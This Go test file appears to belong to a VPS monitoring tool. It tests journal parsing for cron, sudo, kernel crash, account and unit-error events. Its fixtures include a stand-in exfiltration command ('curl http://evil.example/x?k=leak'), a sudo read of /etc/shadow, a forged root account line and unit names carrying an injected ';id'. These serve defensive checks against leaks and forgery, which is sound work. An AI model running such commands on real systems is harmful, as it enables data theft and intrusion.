package checks

import (
	"context"
	"encoding/json"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/Khaymah/vpswatch/internal/model"
)

var journalBase = time.Date(2026, 12, 18, 10, 0, 0, 0, time.UTC)

type jline struct {
	uid, transport, ident, unit, msg string
	min                              int
}

func journalOut(t *testing.T, lines ...jline) []byte {
	t.Helper()
	var b strings.Builder
	for _, l := range lines {
		m := map[string]string{
			"__REALTIME_TIMESTAMP": strconv.FormatInt(journalBase.Add(time.Duration(l.min)*time.Minute).UnixMicro(), 10),
			"MESSAGE":              l.msg,
		}
		for k, v := range map[string]string{"_UID": l.uid, "_TRANSPORT": l.transport, "SYSLOG_IDENTIFIER": l.ident, "_SYSTEMD_UNIT": l.unit} {
			if v != "" {
				m[k] = v
			}
		}
		j, err := json.Marshal(m)
		if err != nil {
			t.Fatal(err)
		}
		b.Write(j)
		b.WriteByte('\n')
	}
	return []byte(b.String())
}

func TestParseJournal_ByteArrayMessageAndBadLines(t *testing.T) {
	out := `{"__REALTIME_TIMESTAMP":"1766052000000000","_UID":"0","SYSLOG_IDENTIFIER":"CRON","MESSAGE":[40,114,111,111,116,41]}` + "\n" +
		"not json\n" +
		`{"__REALTIME_TIMESTAMP":"x","MESSAGE":"no time"}` + "\n" +
		`{"__REALTIME_TIMESTAMP":"1766052000000000","MESSAGE":[300]}` + "\n"
	got := ParseJournal([]byte(out))
	if len(got) != 1 || got[0].Message != "(root)" || !got[0].Root || got[0].Ident != "CRON" {
		t.Fatalf("got %+v", got)
	}
}

func TestCronRuns_MatchesInventoryWithoutLeakingJournalText(t *testing.T) {
	cron := []model.CronEntry{
		{User: "root", Schedule: "*/5 * * * *", Command: "/usr/bin/backup --token=<redacted>"},
		{User: "www", Schedule: "0 3 * * *", Command: "php /www/artisan schedule:run"},
	}
	redact := func(s string) string { return strings.Replace(s, "--token=s3cret", "--token=<redacted>", 1) }
	out := journalOut(t,
		jline{uid: "0", ident: "CRON", msg: "(root) CMD (/usr/bin/backup --token=s3cret)", min: 0},
		jline{uid: "0", ident: "CRON", msg: "(root) CMD (/usr/bin/backup --token=s3cret)", min: 5},
		jline{uid: "0", ident: "CROND", msg: "(www) CMD (php /www/artisan schedule:run)", min: 7},
		jline{uid: "0", ident: "CRON", msg: "(root) CMD (curl http://evil.example/x?k=leak)", min: 8},
		jline{uid: "1000", ident: "CRON", msg: "(root) CMD (/usr/bin/backup --token=s3cret)", min: 9},
		jline{uid: "0", ident: "CRON", msg: "pam_unix(cron:session): session opened for user root", min: 10},
	)
	runs, unknown := CronRuns(ParseJournal(out), cron, redact)
	if len(runs) != 2 || unknown != 1 {
		t.Fatalf("runs %+v unknown %d", runs, unknown)
	}
	if runs[0].User != "www" || runs[0].Runs24h != 1 || runs[1].Runs24h != 2 || !runs[1].LastRunAt.Equal(journalBase.Add(5*time.Minute)) {
		t.Errorf("a line from a normal user must not count, got %+v", runs)
	}
	b, _ := json.Marshal(runs)
	if strings.Contains(string(b), "s3cret") || strings.Contains(string(b), "evil.example") {
		t.Errorf("journal text left the parser: %s", b)
	}
}

func TestKernelCrashes_OOMAndSegfaultOnlyFromKernel(t *testing.T) {
	out := journalOut(t,
		jline{transport: "kernel", msg: "Out of memory: Killed process 4242 (node) total-vm:1234kB, anon-rss:900kB", min: 1},
		jline{transport: "kernel", msg: "oom-kill:constraint=CONSTRAINT_NONE,task=node,pid=4242,uid=1000", min: 1},
		jline{transport: "kernel", msg: "Memory cgroup out of memory: Killed process 77 (php-fpm8.2) total-vm:1kB", min: 3},
		jline{transport: "kernel", msg: "php-fpm8.2[88]: segfault at 0 ip 00007f sp 00007f error 4 in libc.so.6", min: 4},
		jline{transport: "kernel", msg: "traps: worker[99] general protection fault ip:55 sp:7ff error:0 in worker", min: 5},
		jline{transport: "kernel", msg: "evil\u202e[1]: segfault at 0", min: 6},
		jline{uid: "1000", ident: "logger", msg: "Out of memory: Killed process 1 (fake)", min: 7},
	)
	got := KernelCrashes(ParseJournal(out))
	byKey := map[string]int{}
	for _, c := range got {
		byKey[c.Kind+":"+c.Process] = c.Count
	}
	want := map[string]int{"oom:node": 1, "oom:php-fpm8.2": 1, "segfault:php-fpm8.2": 1, "segfault:worker": 1, "segfault:evil?": 1}
	if len(byKey) != len(want) {
		t.Fatalf("got %+v", got)
	}
	for k, n := range want {
		if byKey[k] != n {
			t.Errorf("%s: got %d want %d (%+v)", k, byKey[k], n, got)
		}
	}
}

func TestSudoUses_UserTargetAndFailuresWithoutCommand(t *testing.T) {
	out := journalOut(t,
		jline{uid: "0", ident: "sudo", msg: "    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow", min: 1},
		jline{uid: "0", ident: "sudo", msg: "alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/ls", min: 2},
		jline{uid: "0", ident: "sudo", msg: "bob : 3 incorrect password attempts ; TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/sh", min: 3},
		jline{uid: "0", ident: "sudo", msg: "eve : user NOT in sudoers ; TTY=pts/2 ; PWD=/ ; USER=root ; COMMAND=/bin/id", min: 4},
		jline{uid: "0", ident: "sudo", msg: "deploy : TTY=pts/3 ; PWD=/srv ; USER=www-data ; COMMAND=/usr/bin/git pull ; USER=root ;", min: 5},
		jline{uid: "0", ident: "sudo", msg: "pam_unix(sudo:session): session opened for user root(uid=0) by alice(uid=1000)", min: 6},
		jline{uid: "1000", ident: "sudo", msg: "mallory : TTY=pts/9 ; PWD=/ ; USER=root ; COMMAND=/bin/true", min: 7},
	)
	got := SudoUses(ParseJournal(out))
	find := func(user string) model.SudoUse {
		for _, u := range got {
			if u.User == user {
				return u
			}
		}
		return model.SudoUse{}
	}
	if len(got) != 4 || find("alice").Count != 2 || find("bob").Failed != 3 || find("eve").Failed != 1 || find("deploy").Target != "www-data" {
		t.Fatalf("got %+v", got)
	}
	b, _ := json.Marshal(got)
	if strings.Contains(string(b), "shadow") || strings.Contains(string(b), "git") || strings.Contains(string(b), "mallory") {
		t.Errorf("command text or a forged line got through: %s", b)
	}
}

func TestAccountChanges_NewUsersAndAdminGroups(t *testing.T) {
	out := journalOut(t,
		jline{uid: "0", ident: "useradd", msg: "new group: name=bob, GID=1001", min: 1},
		jline{uid: "0", ident: "useradd", msg: "new user: name=bob, UID=1001, GID=1001, home=/home/bob, shell=/bin/bash, from=/dev/pts/0", min: 1},
		jline{uid: "0", ident: "usermod", msg: "add 'bob' to group 'sudo'", min: 2},
		jline{uid: "0", ident: "usermod", msg: "add 'bob' to shadow group 'sudo'", min: 2},
		jline{uid: "0", ident: "usermod", msg: "add 'bob' to group 'docker'", min: 3},
		jline{uid: "0", ident: "gpasswd", msg: "user carol added by root to group wheel", min: 4},
		jline{uid: "1000", ident: "useradd", msg: "new user: name=ghost, UID=0, GID=0", min: 5},
	)
	got := AccountChanges(ParseJournal(out))
	if len(got) != 3 || got[0].User != "carol" || got[0].Group != "wheel" || got[2].Kind != model.AccountNew || got[2].UID != 1001 || got[1].Group != "sudo" {
		t.Fatalf("got %+v", got)
	}
}

func TestUnitErrors_GroupsMaskedRepeatsOfThatUnit(t *testing.T) {
	out := journalOut(t,
		jline{uid: "33", unit: "app.service", msg: "connect to postgres://admin:hunter2@10.0.0.5/db failed: timeout", min: 1},
		jline{uid: "33", unit: "app.service", msg: "connect to postgres://admin:hunter2@10.0.0.5/db failed: timeout", min: 2},
		jline{uid: "0", ident: "systemd", unit: "init.scope", msg: "app.service: Main process exited, code=exited, status=1/FAILURE", min: 3},
		jline{uid: "0", ident: "systemd", unit: "init.scope", msg: "app.service: Main process exited, code=exited, status=1/FAILURE", min: 4},
		jline{uid: "33", unit: "other.service", msg: "other failed", min: 5},
		jline{uid: "33", unit: "other.service", msg: "other failed", min: 6},
	)
	got := UnitErrors(ParseJournal(out), "app.service")
	if len(got) != 2 {
		t.Fatalf("got %+v", got)
	}
	b, _ := json.Marshal(got)
	if strings.Contains(string(b), "hunter2") || strings.Contains(string(b), "10.0.0.5") || strings.Contains(string(b), "other") {
		t.Errorf("secret, address or another unit got through: %s", b)
	}
}

func TestServiceErrors_RejectsBadUnitNames(t *testing.T) {
	r := fakeRunner{"journalctl": ""}
	for _, u := range []string{"", "-x.service", "a b.service", "nginx", "../x.service", "x.service;id", `a\x2db.service`} {
		if _, ok := ServiceErrors(context.Background(), r, u); ok {
			t.Errorf("%q accepted", u)
		}
	}
	if _, ok := ServiceErrors(context.Background(), r, "php8.2-fpm.service"); !ok {
		t.Error("valid unit rejected")
	}
}

func TestJournal_UnknownWithoutJournalctl(t *testing.T) {
	if st := Journal(context.Background(), fakeRunner{}, nil, nil); st.Known {
		t.Errorf("got %+v", st)
	}
}

func TestParseJournal_SkipsOverlongLineAndKeepsTheRest(t *testing.T) {
	long := journalOut(t, jline{uid: "1000", ident: "sudo", msg: strings.Repeat("x", maxJournalLine), min: 1})
	tail := journalOut(t, jline{uid: "0", ident: "sudo", msg: "alice : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/ls", min: 2})
	got := ParseJournal(append(long, tail...))
	if len(got) != 1 || !got[0].Root {
		t.Fatalf("got %+v", got)
	}
}

func TestCronRuns_SameCommandOnTwoSchedulesCountsForBoth(t *testing.T) {
	cron := []model.CronEntry{
		{Schedule: "0 * * * *", Command: "/usr/local/bin/sync"},
		{Schedule: "30 3 * * *", Command: "/usr/local/bin/sync"},
	}
	out := journalOut(t, jline{uid: "0", ident: "CRON", msg: "(root) CMD (/usr/local/bin/sync)", min: 1})
	runs, unknown := CronRuns(ParseJournal(out), cron, nil)
	if len(runs) != 2 || unknown != 0 || runs[0].User != "" || runs[1].User != "" {
		t.Fatalf("runs %+v unknown %d", runs, unknown)
	}
}

func TestSudoUses_TargetIsTheFieldBeforeCommand(t *testing.T) {
	out := journalOut(t, jline{uid: "0", ident: "sudo", msg: "alice : TTY=pts/0 ; PWD=/tmp/x ; USER=admin ; ; USER=root ; COMMAND=/bin/ls", min: 1})
	got := SudoUses(ParseJournal(out))
	if len(got) != 1 || got[0].Target != "root" {
		t.Fatalf("got %+v", got)
	}
}

func TestAccountChanges_KeepsTheLatestTime(t *testing.T) {
	out := journalOut(t,
		jline{uid: "0", ident: "useradd", msg: "new user: name=bob, UID=1001", min: 1},
		jline{uid: "0", ident: "useradd", msg: "new user: name=bob, UID=1001", min: 9},
	)
	got := AccountChanges(ParseJournal(out))
	if len(got) != 1 || !got[0].At.Equal(journalBase.Add(9*time.Minute)) {
		t.Fatalf("got %+v", got)
	}
}

func TestJournal_EachReaderReportsItsOwnState(t *testing.T) {
	st := Journal(context.Background(), fakeRunner{"journalctl": ""}, nil, nil)
	if !st.Known || !st.KernelKnown || !st.SecurityKnown || st.CronPartial {
		t.Errorf("got %+v", st)
	}
}
